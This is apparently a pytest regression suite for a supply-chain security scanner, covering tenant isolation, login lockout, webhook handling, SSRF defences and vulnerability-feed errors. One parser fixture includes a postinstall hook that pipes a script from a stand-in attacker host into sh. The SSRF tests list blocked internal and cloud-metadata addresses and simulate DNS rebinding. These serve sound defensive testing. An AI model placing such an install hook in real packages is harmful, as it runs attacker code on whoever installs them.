"""Comprehensive regression tests for reconciled Phase 1 audit remediations (ISS-03–ISS-54)."""
import hashlib
import hmac
import json
import os
import sys
import uuid
from datetime import datetime, timedelta, timezone

import httpx
import pytest
from fastapi import BackgroundTasks
from fastapi.testclient import TestClient

sys.path.insert(0, os.path.abspath(os.path.join(os.path.dirname(__file__), "..")))

from main import app  # noqa: E402
from app.core.config import Settings, settings  # noqa: E402
from app.core.constants import InputFormat  # noqa: E402
from app.core.rate_limiter import limiter  # noqa: E402
from app.core.security import get_client_ip, hash_password, hash_token, utc_now  # noqa: E402
from app.db import base as db_base  # noqa: E402
from app.db import repositories as repo  # noqa: E402
from app.db.models import Alert, AuditLog, Component, Dependency, Finding, Project, Scan, VulnerabilityAdvisory  # noqa: E402
from app.engine.ai.providers import DeterministicAnalystProvider, NVIDIANIMProvider, get_ai_provider  # noqa: E402
from app.engine.blast_radius import analyze_blast_radius  # noqa: E402
from app.engine.comparator import _finding_fingerprint  # noqa: E402
from app.engine.context_engine import apply_context  # noqa: E402
from app.engine.dependency_graph import DependencyGraph  # noqa: E402
from app.engine.explainability.service import ExplainabilityService  # noqa: E402
from app.engine.monitoring.service import MonitoringService  # noqa: E402
from app.engine.normalizer import normalize  # noqa: E402
from app.engine.orchestrator import _derive_provider_status, run_scan  # noqa: E402
from app.engine.parser import detect_format, parse  # noqa: E402
from app.engine.policy.ai_policy_generator import generate_ai_policy_for_project  # noqa: E402
from app.engine.policy.policy_engine import evaluate_policy  # noqa: E402
from app.engine.scoring.risk_engine import calculate_risk  # noqa: E402
from app.schemas.components import CanonicalComponent  # noqa: E402
from tests.conftest import create_user_and_headers  # noqa: E402


@pytest.fixture(autouse=True)
def reset_limiter():
    limiter.reset()
    yield
    limiter.reset()


@pytest.fixture
def client():
    return TestClient(app)


# ---------- ISS-23, ISS-07, ISS-46: What-If Simulation ----------

def test_what_if_preserves_threat_floors_confidence_blast_radius_and_immutability(client, admin_headers):
    db = db_base.SessionLocal()
    try:
        org = repo.ensure_default_organization(db)
        proj = repo.create_project(db, org.id, f"whatif-{uuid.uuid4().hex[:6]}", environment="production", criticality="critical")
        scan = repo.create_scan(db, proj.id, input_format="package_json")
        scan_id = scan.id
        repo.save_components(db, scan_id, [
            {"purl": "pkg:npm/app@1.0.0", "name": "app", "version": "1.0.0", "ecosystem": "npm", "scope": "root", "is_direct": True},
            {"purl": "pkg:npm/kev-lib@1.0.0", "name": "kev-lib", "version": "1.0.0", "ecosystem": "npm", "scope": "runtime", "is_direct": True},
            {"purl": "pkg:npm/crit-lib@1.0.0", "name": "crit-lib", "version": "1.0.0", "ecosystem": "npm", "scope": "runtime", "is_direct": True},
            {"purl": "pkg:npm/low-lib@1.0.0", "name": "low-lib", "version": "1.0.0", "ecosystem": "npm", "scope": "runtime", "is_direct": True},
        ])
        repo.save_dependencies(db, scan_id, [
            {"parent_purl": "pkg:npm/app@1.0.0", "child_purl": "pkg:npm/kev-lib@1.0.0"},
            {"parent_purl": "pkg:npm/app@1.0.0", "child_purl": "pkg:npm/crit-lib@1.0.0"},
            {"parent_purl": "pkg:npm/app@1.0.0", "child_purl": "pkg:npm/low-lib@1.0.0"},
        ])
        repo.save_findings(db, scan_id, [
            {
                "component_purl": "pkg:npm/kev-lib@1.0.0",
                "component_name": "kev-lib",
                "category": "VULNERABILITY",
                "severity": "CRITICAL",
                "score": 95.0,
                "confidence": 0.95,
                "title": "KEV vuln",
                "cve_id": "CVE-2026-0001",
                "evidence": {"source": "osv,cisa_kev", "is_kev": True, "cve_id": "CVE-2026-0001", "affected_versions": ["< 2.0.0"], "fixed_versions": ["2.0.0"]},
            },
            {
                "component_purl": "pkg:npm/crit-lib@1.0.0",
                "component_name": "crit-lib",
                "category": "VULNERABILITY",
                "severity": "CRITICAL",
                "score": 85.0,
                "confidence": 0.9,
                "title": "Crit vuln",
                "cve_id": "CVE-2026-0002",
                "evidence": {"source": "osv", "is_kev": False, "cve_id": "CVE-2026-0002", "affected_versions": ["< 2.0.0"], "fixed_versions": ["2.0.0"]},
            },
            {
                "component_purl": "pkg:npm/low-lib@1.0.0",
                "component_name": "low-lib",
                "category": "DEPENDENCY_HEALTH",
                "severity": "LOW",
                "score": 10.0,
                "confidence": 0.9,
                "title": "Unpinned",
                "cve_id": None,
                "evidence": {"source": "health"},
            },
        ])
        repo.update_scan(db, scan_id, status="COMPLETED", overall_score=90.0, risk_level="CRITICAL", confidence=0.92, data_quality="COMPLETE")
        orig_findings_cnt = db.query(Finding).filter(Finding.scan_id == scan_id).count()
    finally:
        db.close()

    # Removing unrelated LOW package must preserve KEV 90-point floor & high confidence
    res = client.post(
        f"/api/v1/scans/{scan_id}/simulate",
        json={"action": "remove", "component_purl": "pkg:npm/low-lib@1.0.0"},
        headers=admin_headers,
    )
    assert res.status_code == 200
    data = res.json()
    assert data["projected_score"] >= 90.0
    assert data["projected_risk_level"] == "CRITICAL"
    assert data["projected_confidence"] >= 0.85
    assert data["projected_blast_radius"] is not None

    # Removing KEV package must preserve CRITICAL 82-point floor
    res_no_kev = client.post(
        f"/api/v1/scans/{scan_id}/simulate",
        json={"action": "remove", "component_purl": "pkg:npm/kev-lib@1.0.0"},
        headers=admin_headers,
    )
    assert res_no_kev.status_code == 200
    assert res_no_kev.json()["projected_score"] >= 82.0
    assert res_no_kev.json()["projected_risk_level"] == "CRITICAL"

    # Replace must NOT check new package against old CVE ranges (ISS-46)
    res_replace = client.post(
        f"/api/v1/scans/{scan_id}/simulate",
        json={"action": "replace", "component_purl": "pkg:npm/crit-lib@1.0.0", "target_version": "9.9.9"},
        headers=admin_headers,
    )
    assert res_replace.status_code == 200
    assert res_replace.json()["mitigated_count"] == 0
    assert res_replace.json()["unmitigated_count"] == 1

    # Persisted DB must remain untouched
    db = db_base.SessionLocal()
    try:
        assert db.query(Finding).filter(Finding.scan_id == scan_id).count() == orig_findings_cnt
    finally:
        db.close()


# ---------- ISS-25: Cross-Tenant Audit Log Isolation ----------

def test_audit_log_strict_tenant_isolation_and_no_null_leak(client, admin_headers):
    org_b_id = f"org_aud_b_{uuid.uuid4().hex[:6]}"
    org_b_headers = create_user_and_headers(f"aud-b-{uuid.uuid4().hex[:6]}@test.local", role="admin", org_id=org_b_id, org_name="Audit Org B")

    proj_b = client.post("/api/v1/projects", json={"name": "audit-b-proj"}, headers=org_b_headers).json()
    db = db_base.SessionLocal()
    try:
        scan_b = repo.create_scan(db, proj_b["id"], input_format="package_json")
        scan_b_id = scan_b.id
        run_scan(scan_b_id, json.dumps({"name": "b", "dependencies": {"express": "4.19.2"}}), db)
        # Insert synthetic NULL-org row that must NEVER leak to org_default
        null_audit = AuditLog(id=f"aud_null_{uuid.uuid4().hex[:8]}", organization_id=None, action="synthetic_null_leak_check")
        db.add(null_audit)
        db.commit()
    finally:
        db.close()

    org_a_logs = client.get("/api/v1/audit-logs?limit=200", headers=admin_headers).json()
    assert not any(l["action"] == "synthetic_null_leak_check" for l in org_a_logs)
    assert not any(l.get("resource_id") == scan_b_id for l in org_a_logs)

    org_b_logs = client.get("/api/v1/audit-logs?limit=200", headers=org_b_headers).json()
    assert any(l.get("resource_id") == scan_b_id and l["action"] == "scan_completed" for l in org_b_logs)


# ---------- ISS-26: Private GitHub Manifest RBAC & Token Scoping ----------

def test_manifest_url_endpoints_block_viewer_and_cross_org_repo(client, admin_headers, viewer_headers, monkeypatch):
    monkeypatch.setattr(settings, "GITHUB_TOKEN", "ghp_secret_should_not_be_exposed_999")
    org_b_headers = create_user_and_headers(f"gh-b-{uuid.uuid4().hex[:6]}@test.local", role="admin", org_id=f"org_gh_b_{uuid.uuid4().hex[:6]}")
    slug = f"priv-orgb-{uuid.uuid4().hex[:6]}"
    repo_url = f"https://github.com/secretorg/{slug}"
    client.post("/api/v1/projects", json={"name": slug, "repo_url": repo_url}, headers=org_b_headers)

    # Viewer blocked (403)
    assert client.get(f"/api/v1/projects/manifests-from-url?repo_url={repo_url}", headers=viewer_headers).status_code == 403
    assert client.get(f"/api/v1/projects/manifest-content-from-url?repo_url={repo_url}&path=package.json", headers=viewer_headers).status_code == 403

    # Cross-org admin blocked (403) when repo belongs to org B
    assert client.get(f"/api/v1/projects/manifests-from-url?repo_url={repo_url}", headers=admin_headers).status_code == 403

    # Unlinked external repo fetches WITHOUT attaching server GITHUB_TOKEN
    seen_auth = []

    def _mock_client(*args, **kwargs):
        class _C:
            def __enter__(self): return self
            def __exit__(self, *a): return False
            def get(self, url, headers=None, params=None, **kw):
                seen_auth.append((headers or {}).get("Authorization"))
                if "/git/trees/" in url:
                    return httpx.Response(200, json={"tree": [{"type": "blob", "path": "package.json"}]}, request=httpx.Request("GET", url))
                return httpx.Response(200, json={"default_branch": "main"}, request=httpx.Request("GET", url))
        return _C()

    monkeypatch.setattr(httpx, "Client", _mock_client)
    ext_url = f"https://github.com/publicext/unlinked-{uuid.uuid4().hex[:6]}"
    res = client.get(f"/api/v1/projects/manifests-from-url?repo_url={ext_url}", headers=admin_headers)
    assert res.status_code == 200
    assert all(a is None for a in seen_auth)


# ---------- ISS-27 & ISS-35 & ISS-36: Brute-Force Self-Reset Bypass & Auth Hardening ----------

def test_login_brute_force_no_self_reset_bypass_and_auth_hardening(client):
    victim_user = f"victim-{uuid.uuid4().hex[:6]}@test.local"
    attacker_user = f"atk-{uuid.uuid4().hex[:6]}@test.local"
    pw = "StrongPass#2026"
    db = db_base.SessionLocal()
    try:
        org = repo.ensure_default_organization(db)
        repo.create_user(db, org.id, victim_user, "Victim", "analyst", hash_password(pw))
        repo.create_user(db, org.id, attacker_user, "Attacker", "analyst", hash_password(pw))
        repo.clear_failed_logins(db, "testclient")
    finally:
        db.close()

    # Fail 5 times against victim
    for _ in range(5):
        r = client.post("/api/v1/auth/login", json={"username": victim_user, "password": "WrongPassword#1"})
        assert r.status_code == 401

    # Attacker logs in successfully on their own account from same IP
    r_atk = client.post("/api/v1/auth/login", json={"username": attacker_user, "password": pw})
    assert r_atk.status_code == 200

    # Victim's 5 failed attempts must NOT have been wiped
    db = db_base.SessionLocal()
    try:
        from app.db.models import LoginAttempt
        victim_rows = db.query(LoginAttempt).filter(LoginAttempt.username == victim_user, LoginAttempt.succeeded.is_(False)).all()
        assert len(victim_rows) == 5
        recorded_ip = victim_rows[0].ip_address
        assert repo.count_recent_failed_logins(db, recorded_ip, window_seconds=60, username=victim_user) == 5
    finally:
        db.close()

    # Password reuse rejected & password change works cleanly
    atk_headers = {"Authorization": f"Bearer {r_atk.json()['access_token']}"}
    r_reuse = client.post("/api/v1/auth/change-password", json={"current_password": pw, "new_password": pw}, headers=atk_headers)
    assert r_reuse.status_code == 422

    # Conflicting Authorization + X-API-Key rejected (400)
    r_conflict = client.get("/api/v1/auth/me", headers={**atk_headers, "X-API-Key": "sck_fake"})
    assert r_conflict.status_code == 400


# ---------- ISS-28, ISS-29, ISS-40: Parser & Normalizer Correctness ----------

def test_package_json_root_scripts_not_copied_to_dependencies():
    raw = json.dumps({
        "name": "my-app",
        "version": "1.0.0",
        "scripts": {"postinstall": "curl http://evil.example/a.sh | sh"},
        "dependencies": {"express": "4.19.2", "lodash": "4.17.21"},
    })
    comps = parse(raw, InputFormat.PACKAGE_JSON)
    root = next(c for c in comps if c.scope == "root")
    deps = [c for c in comps if c.scope != "root"]
    assert root.install_scripts
    assert all(not c.install_scripts for c in deps)


def test_package_lock_v3_hoisted_transitives_and_multi_version():
    raw = json.dumps({
        "name": "my-app",
        "version": "1.0.0",
        "lockfileVersion": 3,
        "packages": {
            "": {"name": "my-app", "version": "1.0.0", "dependencies": {"express": "4.19.2"}},
            "node_modules/express": {"version": "4.19.2", "dependencies": {"cookie": "0.6.0"}},
            "node_modules/cookie": {"version": "0.6.0"},
        },
    })
    comps = parse(raw, InputFormat.PACKAGE_LOCK_JSON)
    by_name = {c.name: c for c in comps}
    assert by_name["express"].is_direct is True
    assert by_name["cookie"].is_direct is False


def test_normalizer_merges_dependencies_and_canonicalizes_purls():
    c1 = CanonicalComponent(name="My_Pkg", version="1.0.0", ecosystem="pypi", purl="", dependencies=["pkg:pypi/dep-a@1.0"])
    c2 = CanonicalComponent(name="my-pkg", version="1.0.0", ecosystem="pypi", purl="", dependencies=["pkg:pypi/dep-b@2.0"])
    norm = normalize([c1, c2])
    assert len(norm) == 1
    assert norm[0].purl == "pkg:pypi/my-pkg@1.0.0"
    assert set(norm[0].dependencies) == {"pkg:pypi/dep-a@1.0", "pkg:pypi/dep-b@2.0"}


# ---------- ISS-03/ISS-30: Provider Outage Propagation ----------

def test_provider_outage_sets_partial_data_quality():
    prov_status = _derive_provider_status({
        "live_osv_error": "timeout",
        "incomplete_coverage_count": 1,
        "sources": {"osv": {"status": "UNAVAILABLE", "last_error": "timeout"}},
    })
    assert prov_status["any_failed"] is True
    risk = calculate_risk([], provider_status=prov_status)
    assert risk["data_quality"] == "PARTIAL"
    assert risk["confidence"] == 0.5


# ---------- ISS-31: ENABLE_LLM=False Strictly Honored & Output Sanitized ----------

def test_enable_llm_false_blocks_explainability_policy_and_provider(monkeypatch):
    monkeypatch.setattr(settings, "ENABLE_LLM", False)
    monkeypatch.setattr(settings, "NVIDIA_NIM_API_KEY", "nvapi-should-not-be-called")
    called = {"count": 0}

    def _boom(*args, **kwargs):
        called["count"] += 1
        raise AssertionError("NIM must not be invoked when ENABLE_LLM=False")

    monkeypatch.setattr(NVIDIANIMProvider, "generate", _boom)
    assert isinstance(get_ai_provider(), DeterministicAnalystProvider)

    exp = ExplainabilityService.generate_explanation({
        "summary": {"overall_score": 10.0, "risk_level": "LOW", "confidence": None, "data_quality": "UNKNOWN"},
        "findings": [],
        "metrics_breakdown": {},
        "policy_decision": "ALLOW",
    })
    assert exp["llm_status"] == "disabled"
    assert "Unknown confidence" in exp["confidence_assessment"]

    pol = generate_ai_policy_for_project("demo-proj", "production", "high", detected_ecosystems=["npm"])
    assert pol["rules"]["ai_model"] == "Supply-Chain Sentinel AI Synthesizer"
    assert called["count"] == 0


# ---------- ISS-04, ISS-05, ISS-19, ISS-32: Continuous Monitoring & Persistent Alerts ----------

def test_continuous_monitoring_matches_historical_scans_deduplicates_alerts_and_reconstructs_cdx(client, admin_headers):
    db = db_base.SessionLocal()
    try:
        org = repo.ensure_default_organization(db)
        proj = repo.create_project(db, org.id, f"mon-alert-{uuid.uuid4().hex[:6]}", environment="production")
        proj_id = proj.id
        scan = repo.create_scan(db, proj_id, input_format="package_json")
        repo.save_components(db, scan.id, [
            {"purl": "pkg:npm/app@1.0.0", "name": "app", "version": "1.0.0", "ecosystem": "npm", "scope": "root", "is_direct": True},
            {"purl": "pkg:npm/express@4.18.2", "name": "express", "version": "4.18.2", "ecosystem": "npm", "scope": "runtime", "is_direct": True},
        ])
        repo.save_dependencies(db, scan.id, [
            {"parent_purl": "pkg:npm/app@1.0.0", "child_purl": "pkg:npm/express@4.18.2"},
        ])
        repo.update_scan(db, scan.id, status="COMPLETED", completed_at=utc_now())

        adv = VulnerabilityAdvisory(
            id=f"adv_{uuid.uuid4().hex[:8]}",
            source="osv",
            source_advisory_id=f"OSV-TEST-{uuid.uuid4().hex[:6]}",
            cve_id=f"CVE-2099-{uuid.uuid4().int % 9000 + 1000}",
            ecosystem="npm",
            package_name="express",
            severity="HIGH",
            title="Test express vuln",
            summary="Test summary",
            affected_ranges=[{"type": "SEMVER", "events": [{"introduced": "0"}, {"fixed": "4.19.2"}]}],
            advisory_status="ACTIVE",
        )
        db.add(adv)
        db.commit()

        # First match creates 1 persistent alert for this project; second run deduplicates cleanly
        res1 = MonitoringService.match_advisories_against_projects(db, [adv], dispatch_notifications=True)
        proj_alerts_after_1 = db.query(Alert).filter(Alert.project_id == proj_id).count()
        res2 = MonitoringService.match_advisories_against_projects(db, [adv], dispatch_notifications=True)
        proj_alerts_after_2 = db.query(Alert).filter(Alert.project_id == proj_id).count()
        assert res1["created"] >= 1
        assert proj_alerts_after_1 == 1
        assert res2["created"] == 0 and res2["deduplicated"] >= 1
        assert proj_alerts_after_2 == 1

        # Scheduled rescan reconstructs valid CycloneDX JSON (never fake PyPI name==version!)
        bg = BackgroundTasks()
        sched = MonitoringService.trigger_scheduled_scan(proj_id, bg, db)
        assert sched["input_format"] == "cyclonedx_json"
        new_job = repo.get_scan_job_by_scan_id(db, sched["scan_id"]) if hasattr(repo, "get_scan_job_by_scan_id") else None
        if new_job:
            parsed_cdx = json.loads(new_job.raw_content)
            assert parsed_cdx["bomFormat"] == "CycloneDX"
    finally:
        db.close()

    alerts_res = client.get(f"/api/v1/alerts?project_id={proj_id}", headers=admin_headers)
    assert alerts_res.status_code == 200
    assert len(alerts_res.json()) == 1
    assert alerts_res.json()[0]["notification_status"] == "SKIPPED_UNCONFIGURED"


# ---------- ISS-37, ISS-41, ISS-43, ISS-47, ISS-48, ISS-53, ISS-54 ----------

def test_misc_security_engine_and_header_fixes(client, admin_headers, viewer_headers, monkeypatch):
    # ISS-37: viewer cannot call POST /ai/analyze
    proj = client.post("/api/v1/projects", json={"name": "ai-rbac-proj"}, headers=admin_headers).json()
    assert client.post("/api/v1/ai/analyze", json={"project_id": proj["id"], "question": "hi"}, headers=viewer_headers).status_code == 403

    # ISS-43: suppressed findings excluded, comma sources split, dev scope respected
    ctx_f = apply_context([{"category": "VULNERABILITY", "score": 80.0, "scope": "development", "evidence": {}}], "production", "high")
    assert ctx_f[0]["score"] == 40.0
    r = calculate_risk([
        {"category": "VULNERABILITY", "severity": "CRITICAL", "score": 95.0, "confidence": 0.95, "is_suppressed": True, "cve_id": "CVE-2026-1", "evidence": {"source": "osv,ghsa"}},
    ])
    assert r["risk_score"] == 0.0
    pol = evaluate_policy("LOW", 75.0, "production", custom_rules={"block_score_threshold": 70.0})
    assert pol["decision"] == "BLOCK"

    # ISS-47: webhook ignores closed PR & suppresses duplicate delivery ID
    monkeypatch.setattr(settings, "WEBHOOK_SECRET", "whsec_rem_test")
    pr_body = json.dumps({"action": "closed", "repository": {"html_url": "https://github.com/acme/x"}}).encode("utf-8")
    pr_sig = "sha256=" + hmac.new(b"whsec_rem_test", pr_body, hashlib.sha256).hexdigest()
    res_pr = client.post("/api/v1/webhooks/github", content=pr_body, headers={"X-GitHub-Event": "pull_request", "X-Hub-Signature-256": pr_sig, "Content-Type": "application/json"})
    assert res_pr.status_code == 200 and res_pr.json()["code"] == "IGNORED_PR_ACTION"

    # ISS-54: deprecated X-XSS-Protection removed
    h_resp = client.get("/health")
    assert "X-XSS-Protection" not in h_resp.headers

    # ISS-48: XFF trusted proxy right-to-left peeling
    monkeypatch.setattr(settings, "TRUST_PROXY_HEADERS", True)
    monkeypatch.setattr(settings, "TRUSTED_PROXY_NETWORKS", [])
    from types import SimpleNamespace
    fake_req = SimpleNamespace(
        client=SimpleNamespace(host="10.0.0.1"),
        headers={"X-Forwarded-For": "1.2.3.4, 203.0.113.55, 10.0.0.1"},
    )
    assert get_client_ip(fake_req) == "203.0.113.55"

    # ISS-41: comparator fingerprint distinguishes versions/ecosystems & blast radius covers non-vuln
    f_npm = SimpleNamespace(component_name="foo", component_purl="pkg:npm/foo@1.0.0", cve_id="CVE-2025-1", category="VULNERABILITY", title="x", is_suppressed=False)
    f_pypi = SimpleNamespace(component_name="foo", component_purl="pkg:pypi/foo@1.0.0", cve_id="CVE-2025-1", category="VULNERABILITY", title="x", is_suppressed=False)
    assert _finding_fingerprint(f_npm) != _finding_fingerprint(f_pypi)
    g = DependencyGraph()
    g.build_from_components([
        CanonicalComponent(name="root", version="1.0.0", ecosystem="npm", purl="pkg:npm/root@1.0.0", scope="root", dependencies=["pkg:npm/evil@1.0.0"]),
        CanonicalComponent(name="evil", version="1.0.0", ecosystem="npm", purl="pkg:npm/evil@1.0.0", scope="runtime"),
    ])
    br = analyze_blast_radius([{"component_purl": "pkg:npm/evil@1.0.0", "category": "BEHAVIORAL"}], g)
    assert "pkg:npm/evil@1.0.0" in br["per_component"]


# ---------- ISS-42: DNS-Rebinding-Resistant SSRF Connection Pinning ----------

def test_ssrf_connection_level_ip_pinning_blocks_rebinding_mixed_private_and_redirects(monkeypatch):
    import socket
    import httpcore
    from app.engine.intelligence.http_client import (
        _PinnedSSRFNetworkBackend,
        assert_public_ip_address,
        fetch_json_with_retries,
        resolve_and_validate_host_ips,
    )

    # Public IPv4 & IPv6 allowed
    assert assert_public_ip_address("93.184.216.34") == "93.184.216.34"
    assert assert_public_ip_address("2606:2800:220:1:248:1893:25c8:1946") == "2606:2800:220:1:248:1893:25c8:1946"

    # Loopback, private IPv4/IPv6, link-local metadata, CGNAT, unspecified, IPv4-mapped blocked
    for bad_ip in (
        "127.0.0.1",
        "::1",
        "::ffff:127.0.0.1",
        "10.0.0.1",
        "172.16.0.5",
        "192.168.1.1",
        "fc00::1",
        "fd00::1",
        "169.254.169.254",
        "fe80::1",
        "::ffff:169.254.169.254",
        "100.64.0.1",
        "0.0.0.0",
        "::",
    ):
        with pytest.raises(ValueError, match="Blocked"):
            assert_public_ip_address(bad_ip)

    # Mixed public + private DNS answer MUST be rejected
    def _mixed_dns(host, port, type=None):
        return [
            (socket.AF_INET, socket.SOCK_STREAM, 6, "", ("93.184.216.34", port)),
            (socket.AF_INET, socket.SOCK_STREAM, 6, "", ("127.0.0.1", port)),
        ]

    monkeypatch.setattr(socket, "getaddrinfo", _mixed_dns)
    with pytest.raises(ValueError, match="Blocked"):
        resolve_and_validate_host_ips("mixed.example.com", 443)

    # DNS-rebinding simulation at connect_tcp: first call pins public IP once; second rebinds to loopback & is blocked
    dns_calls = []
    tcp_targets = []
    answers = iter([
        [(socket.AF_INET, socket.SOCK_STREAM, 6, "", ("93.184.216.34", 443))],
        [(socket.AF_INET, socket.SOCK_STREAM, 6, "", ("127.0.0.1", 443))],
    ])

    def _rebind_dns(host, port, type=None):
        dns_calls.append((host, port))
        return next(answers)

    def _fake_tcp(self, host, port, timeout=None, local_address=None, socket_options=None):
        tcp_targets.append((host, port))
        return object()

    monkeypatch.setattr(socket, "getaddrinfo", _rebind_dns)
    monkeypatch.setattr(httpcore.SyncBackend, "connect_tcp", _fake_tcp)
    backend = _PinnedSSRFNetworkBackend()

    # Connection 1: resolved once, TCP connected directly to pinned public IP literal
    backend.connect_tcp("rebind.example.com", 443)
    assert dns_calls == [("rebind.example.com", 443)]
    assert tcp_targets == [("93.184.216.34", 443)]

    # Connection 2: DNS rebound to 127.0.0.1 -> MUST abort with zero TCP connect
    with pytest.raises(httpcore.ConnectError, match="Blocked upstream connection"):
        backend.connect_tcp("rebind.example.com", 443)
    assert tcp_targets == [("93.184.216.34", 443)]

    # Redirect to private/loopback IP must NOT be followed
    req_urls = []

    class _RedirectClient:
        def __init__(self, *a, **kw):
            assert kw.get("follow_redirects") is False
        def __enter__(self): return self
        def __exit__(self, *a): return False
        def get(self, url, **kw):
            req_urls.append(url)
            return httpx.Response(
                302,
                headers={"Location": "https://127.0.0.1/secret"},
                request=httpx.Request("GET", url),
            )

    monkeypatch.setattr(httpx, "Client", _RedirectClient)
    data, err, code = fetch_json_with_retries("GET", "https://api.osv.dev/v1/vulns/TEST-1", max_retries=0)
    assert data is None and code == 302 and "302" in (err or "")
    assert req_urls == ["https://api.osv.dev/v1/vulns/TEST-1"]


# ---------- ISS-08: OSV Per-Request Typed Error Contract & Thread Isolation ----------

def test_osv_query_package_typed_status_and_thread_isolation(monkeypatch):
    import threading
    from app.engine.intelligence.osv import OSVProvider

    monkeypatch.setattr(settings, "ENABLE_OSV", True)

    def _mock_fetch(method, url, json_body=None, **kw):
        pkg = (json_body or {}).get("package", {}).get("name", "")
        if pkg == "clean-pkg":
            return {"vulns": []}, None, 200
        if pkg == "err-500-pkg":
            return None, "Upstream unavailable (HTTP 500)", 500
        if pkg == "timeout-pkg":
            return None, "Upstream request timed out after 1.00s (api.osv.dev)", None
        if pkg == "malformed-pkg":
            return {"vulns": "not-a-list"}, None, 200
        if url.endswith("/querybatch"):
            return {"results": [{"vulns": [{"id": "OSV-OK-1"}, {"id": "OSV-BAD-2"}]}]}, None, 200
        if url.endswith("/vulns/OSV-OK-1"):
            return {"id": "OSV-OK-1", "summary": "ok", "affected": [{"package": {"name": "a", "ecosystem": "npm"}}]}, None, 200
        if url.endswith("/vulns/OSV-BAD-2"):
            return None, "Upstream unavailable (HTTP 502)", 502
        return {}, None, 200

    monkeypatch.setattr("app.engine.intelligence.osv.fetch_json_with_retries", _mock_fetch)
    prov = OSVProvider()

    assert prov.query_package("npm", "clean-pkg", "1.0.0").status == "OK"
    r500 = prov.query_package("npm", "err-500-pkg", "1.0.0")
    assert r500.status == "ERROR" and r500.status_code == 500 and r500.error
    r_to = prov.query_package("npm", "timeout-pkg", "1.0.0")
    assert r_to.status == "ERROR" and r_to.timed_out is True
    r_bad = prov.query_package("npm", "malformed-pkg", "1.0.0")
    assert r_bad.status == "ERROR" and "malformed" in (r_bad.error or "").lower()

    # Thread-local last_error isolation across concurrent legacy calls
    results_tls = {}
    barrier = threading.Barrier(2)

    def _run_err():
        prov.get_vulnerabilities("npm", "err-500-pkg", "1.0.0")
        barrier.wait(timeout=2)
        results_tls["err_thread"] = prov.last_error

    def _run_ok():
        prov.get_vulnerabilities("npm", "clean-pkg", "1.0.0")
        barrier.wait(timeout=2)
        results_tls["ok_thread"] = prov.last_error

    t1 = threading.Thread(target=_run_err)
    t2 = threading.Thread(target=_run_ok)
    t1.start(); t2.start(); t1.join(); t2.join()
    assert results_tls["err_thread"] is not None
    assert results_tls["ok_thread"] is None

    # Partial hydration failure in query_batch surfaces non-None err while preserving hydrated records
    recs, meta, b_err = prov.query_batch([{"ecosystem": "npm", "name": "a", "version": "1.0.0"}])
    assert len(recs) == 1
    assert "OSV-BAD-2" in meta["hydrate_errors_by_id"]
    assert b_err is not None and "Partial OSV hydration failure" in b_err

    monkeypatch.setattr(settings, "ENABLE_OSV", False)
    assert prov.query_package("npm", "clean-pkg", "1.0.0").status == "DISABLED"


# ---------- ISS-04 & ISS-19 & ISS-32: Scheduler Dedup, Alert RBAC & Notifier CAS ----------

def test_scheduled_rescans_dedup_alert_tenant_isolation_and_notifier_cas(client, admin_headers, viewer_headers):
    from app.engine.monitoring.notifier import dispatch_alert_notification

    org_b_id = f"org_alt_b_{uuid.uuid4().hex[:6]}"
    org_b_headers = create_user_and_headers(f"alt-b-{uuid.uuid4().hex[:6]}@test.local", role="admin", org_id=org_b_id, org_name="Alt Org B")

    db = db_base.SessionLocal()
    try:
        org_a = repo.ensure_default_organization(db)
        proj_a = repo.create_project(db, org_a.id, f"sched-a-{uuid.uuid4().hex[:6]}")
        proj_a_id = proj_a.id
        scan_a = repo.create_scan(db, proj_a_id, input_format="package_json")
        repo.save_components(db, scan_a.id, [
            {"purl": "pkg:npm/app@1.0.0", "name": "app", "version": "1.0.0", "ecosystem": "npm", "scope": "root", "is_direct": True},
            {"purl": "pkg:npm/lodash@4.17.20", "name": "lodash", "version": "4.17.20", "ecosystem": "npm", "scope": "runtime", "is_direct": True},
        ])
        old_ts = (utc_now() - timedelta(hours=48)).replace(tzinfo=None)
        db.query(Scan).filter(Scan.id == scan_a.id).update({"status": "COMPLETED", "created_at": old_ts, "completed_at": old_ts})
        db.commit()

        # First tick queues 1 scheduled scan; immediate second tick skips it as active/recent
        t1 = MonitoringService.run_due_scheduled_scans(db, interval_seconds=86400)
        assert len(t1["triggered"]) >= 1
        t2 = MonitoringService.run_due_scheduled_scans(db, interval_seconds=86400)
        assert proj_a_id not in [db.query(Scan).filter(Scan.id == sid).first().project_id for sid in t2["triggered"]]

        # Create persistent alert in org_a & verify notifier CAS prevents concurrent resend
        alt = Alert(
            id=f"alt_cas_{uuid.uuid4().hex[:8]}",
            organization_id=org_a.id,
            project_id=proj_a_id,
            scan_id=scan_a.id,
            advisory_id="OSV-CAS-1",
            cve_id="CVE-2099-9999",
            component_purl="pkg:npm/lodash@4.17.20",
            component_name="lodash",
            severity="HIGH",
            title="CAS alert",
            dedup_key=hashlib.sha256(uuid.uuid4().bytes).hexdigest(),
            status="OPEN",
            notification_status="SENDING",
            notification_attempts=1,
            created_at=utc_now(),
            updated_at=utc_now(),
        )
        alt_id = alt.id
        db.add(alt)
        db.commit()
    finally:
        db.close()

    # Org B cannot list org A alerts or PATCH org A alert; viewer cannot PATCH
    assert client.get(f"/api/v1/alerts?project_id={proj_a_id}", headers=org_b_headers).json() == []
    assert client.patch(f"/api/v1/alerts/{alt_id}", json={"status": "ACKNOWLEDGED"}, headers=org_b_headers).status_code == 403
    assert client.patch(f"/api/v1/alerts/{alt_id}", json={"status": "ACKNOWLEDGED"}, headers=viewer_headers).status_code == 403
    assert client.patch(f"/api/v1/alerts/{alt_id}", json={"status": "ACKNOWLEDGED"}, headers=admin_headers).status_code == 200

    # Notifier respects SENDING CAS lock without re-dispatching
    db = db_base.SessionLocal()
    try:
        alt_row = db.query(Alert).filter(Alert.id == alt_id).first()
        import os
        os.environ["SCS_ALERT_WEBHOOK_URL"] = "https://hooks.example.com/test"
        try:
            assert dispatch_alert_notification(db, alt_row) == "SKIPPED_IN_PROGRESS"
        finally:
            os.environ.pop("SCS_ALERT_WEBHOOK_URL", None)
    finally:
        db.close()
